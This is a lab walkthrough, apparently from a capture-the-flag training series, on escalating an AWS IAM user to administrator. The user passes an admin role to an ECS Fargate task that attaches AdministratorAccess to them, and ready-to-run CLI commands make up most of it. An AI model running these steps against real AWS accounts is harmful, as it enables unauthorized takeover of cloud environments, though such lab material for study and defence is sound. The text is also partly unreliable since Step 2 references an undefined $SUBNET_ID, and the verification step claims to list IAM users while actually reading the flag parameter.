# Guided Walkthrough: Privilege Escalation via iam:PassRole + ecs:RegisterTaskDefinition + ecs:RunTask

This scenario demonstrates a privilege escalation vulnerability where a user has permissions to pass IAM roles to ECS tasks (`iam:PassRole`), register ECS task definitions (`ecs:RegisterTaskDefinition`), and run ECS tasks (`ecs:RunTask`). The attacker can create a malicious ECS task definition that uses an administrative execution role, then launch it on AWS Fargate to modify IAM permissions and grant themselves administrator access.

ECS Fargate provides serverless container execution where tasks receive temporary credentials based on their task execution role. By combining `iam:PassRole` with ECS task definition registration and task execution permissions, an attacker can leverage the container platform to run arbitrary code with elevated privileges. Unlike EC2 instances, ECS Fargate tasks are ephemeral, execute quickly, and leave minimal forensic evidence beyond CloudTrail logs.

The attack works by registering a task definition that specifies an admin role and contains a containerized AWS CLI command to attach the AdministratorAccess policy to the starting user. When the task runs on Fargate, it executes with the admin role's credentials and persistently elevates the attacker's privileges. This technique is particularly stealthy because ECS tasks can complete in seconds and automatically clean up their infrastructure.

## The Challenge

You start as `pl-prod-ecs-004-to-admin-starting-user` — an IAM user whose credentials you have obtained. Your goal is to reach effective administrator access.

Your starting permissions include `iam:PassRole` on `pl-prod-ecs-004-to-admin-target-role`, along with `ecs:RegisterTaskDefinition` and `ecs:RunTask`. There is also an ECS cluster (`pl-prod-ecs-004-cluster`) already deployed and waiting. The admin role (`pl-prod-ecs-004-to-admin-target-role`) has `AdministratorAccess` and trusts `ecs-tasks.amazonaws.com` as its principal.

The key insight: you do not need direct IAM write permissions on your own user. You can make an ECS task do it for you — running as the admin role.

## Reconnaissance

First, confirm who you are and verify your permissions are in place:

```bash
aws sts get-caller-identity
```

Save your account ID — you will need it to build the role ARNs later:

```bash
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
```

Check what the admin target role looks like — specifically its trust policy — to confirm it trusts ECS tasks:

```bash
aws iam get-role --role-name pl-prod-ecs-004-to-admin-target-role
```

You will see `ecs-tasks.amazonaws.com` in the trust policy's `Principal` block. That means you can pass this role to an ECS task definition.

Find a subnet in the `pathfinding` VPC (needed for the Fargate task's network configuration):

```bash
# Discover the custom network deployed by the lab environment.
LAB_VPC=$(aws ec2 describe-vpcs \
  --filters "Name=tag:Name,Values=pathfinding" "Name=is-default,Values=false" \
  --query 'Vpcs[].VpcId' --output text) || exit 1

if [[ ! "$LAB_VPC" =~ ^vpc-[0-9a-f]+$ ]]; then
  echo "Expected exactly one custom pathfinding VPC. Check the account, region, and lab environment deployment." >&2
  exit 1
fi

LAB_SUBNET=$(aws ec2 describe-subnets \
  --filters "Name=vpc-id,Values=$LAB_VPC" \
    "Name=tag:Name,Values=pathfinding Operational Subnet 1" \
    "Name=map-public-ip-on-launch,Values=true" \
  --query 'Subnets[].SubnetId' --output text) || exit 1

if [[ ! "$LAB_SUBNET" =~ ^subnet-[0-9a-f]+$ ]]; then
  echo "Expected exactly one public Pathfinding Operational Subnet 1 in $LAB_VPC." >&2
  exit 1
fi

echo "Pathfinding VPC: $LAB_VPC"
echo "Public subnet: $LAB_SUBNET"
```

Save that subnet ID — you will need it when launching the task.

## Exploitation

### Step 1: Register a malicious ECS task definition

Register a task definition that uses the admin role as both the task role and the execution role, and specifies an AWS CLI command to attach `AdministratorAccess` to yourself:

> [!ONLINE]
> **Online labs:** Containers in the online labs environment have no outbound internet access, so the public image in this step will not pull. Substitute the Lab Image value shown in your lab terminal (export it as `LAB_IMAGE`) for `public.ecr.aws/aws-cli/aws-cli:latest` -- it already includes the AWS CLI.

**Self-hosted (default):**

```bash
aws ecs register-task-definition \
  --family pl-prod-ecs-004-privesc \
  --task-role-arn arn:aws:iam::${ACCOUNT_ID}:role/pl-prod-ecs-004-to-admin-target-role \
  --execution-role-arn arn:aws:iam::${ACCOUNT_ID}:role/pl-prod-ecs-004-to-admin-target-role \
  --network-mode awsvpc \
  --requires-compatibilities FARGATE \
  --cpu 256 --memory 512 \
  --container-definitions '[{"name":"privesc","image":"public.ecr.aws/aws-cli/aws-cli:latest","command":["iam","attach-user-policy","--user-name","pl-prod-ecs-004-to-admin-starting-user","--policy-arn","arn:aws:iam::aws:policy/AdministratorAccess"]}]'
```

**Online labs:**

```bash
LAB_IMAGE="<the Lab Image value shown in your lab terminal>"
# ($LAB_IMAGE is spliced into the single-quoted JSON with the '"…"' idiom)
aws ecs register-task-definition \
  --family pl-prod-ecs-004-privesc \
  --task-role-arn arn:aws:iam::${ACCOUNT_ID}:role/pl-prod-ecs-004-to-admin-target-role \
  --execution-role-arn arn:aws:iam::${ACCOUNT_ID}:role/pl-prod-ecs-004-to-admin-target-role \
  --network-mode awsvpc \
  --requires-compatibilities FARGATE \
  --cpu 256 --memory 512 \
  --container-definitions '[{"name":"privesc","image":"'"$LAB_IMAGE"'","command":["iam","attach-user-policy","--user-name","pl-prod-ecs-004-to-admin-starting-user","--policy-arn","arn:aws:iam::aws:policy/AdministratorAccess"]}]'
```

The `--task-role-arn` is what matters for the privilege escalation: the running container receives temporary credentials for that role via the ECS task metadata endpoint. Because you specified `iam:AttachUserPolicy` as the container command, the task will use those admin credentials to attach `AdministratorAccess` to your starting user the moment it starts.

### Step 2: Launch the task on Fargate

```bash
TASK_ARN=$(aws ecs run-task \
  --cluster pl-prod-ecs-004-cluster \
  --task-definition pl-prod-ecs-004-privesc \
  --launch-type FARGATE \
  --network-configuration "awsvpcConfiguration={subnets=[$SUBNET_ID],assignPublicIp=ENABLED}" \
  --query 'tasks[0].taskArn' --output text)
```

The task will provision, start, execute the AWS CLI command, and stop — all within a few seconds. The `AdministratorAccess` policy attachment is permanent on your IAM user even after the task exits.

### Step 3: Monitor task completion

```bash
aws ecs describe-tasks \
  --cluster pl-prod-ecs-004-cluster \
  --tasks "$TASK_ARN"
```

Wait for the task to reach `STOPPED` status with an exit code of `0` on the container.


## Verification

Confirm the policy attachment succeeded:

```bash
aws iam list-attached-user-policies --user-name pl-prod-ecs-004-to-admin-starting-user
```

You should see `AdministratorAccess` (`arn:aws:iam::aws:policy/AdministratorAccess`) in the output.

Now verify the effective admin access with your starting user credentials:

```bash
aws ssm get-parameter --name /pathfinding-labs/flags/ecs-004-to-admin --query 'Parameter.Value' --output text
```

A successful response listing all IAM users confirms you have administrator access.

## Capture the Flag

Admin access isn't the finish line — the flag is. Every Pathfinding Labs scenario stores a flag in a well-known location, and retrieving it is how you prove the end-to-end attack worked. For `to-admin` scenarios like this one, the flag lives in AWS Systems Manager Parameter Store at a predictable path under `/pathfinding-labs/flags/`. Reading it requires `ssm:GetParameter` on that specific parameter, which the `AdministratorAccess` managed policy now granted to your starting user provides implicitly.

Using your starting user credentials (which, thanks to the previous step, now hold `AdministratorAccess`), read the flag:

```bash
aws ssm get-parameter \
    --name /pathfinding-labs/flags/ecs-004-to-admin \
    --query 'Parameter.Value' \
    --output text
# flag{...}  — your scenario-specific flag value
```

The value printed is the flag you submit to complete the challenge. Its exact contents are deployment-specific (the default ships in `flags.default.yaml` in the repo root; vendors running hosted labs can swap in their own set via `plabs init --flag-file` or `plabs flags import`). The retrieval mechanism and path are identical across every `to-admin` scenario, so this same command works as the final step for any of them — only the scenario ID in the path changes.

## What Happened

You exploited the combination of `iam:PassRole`, `ecs:RegisterTaskDefinition`, and `ecs:RunTask` to indirectly grant yourself admin permissions without ever directly calling an IAM write API as your starting user. The ECS task acted as a proxy — running inside a container with the admin role's credentials — and made the privileged IAM call on your behalf.

This pattern appears in real environments whenever developers are granted "ECS operator" permissions without careful scoping of `iam:PassRole`. Any user who can pass a high-privilege role to an ECS task and launch that task effectively has all permissions of that role. The attack is particularly hard to catch in real time because the task completes in seconds, the container image comes from a public registry, and the only lasting artifact is the policy attachment on your IAM user.
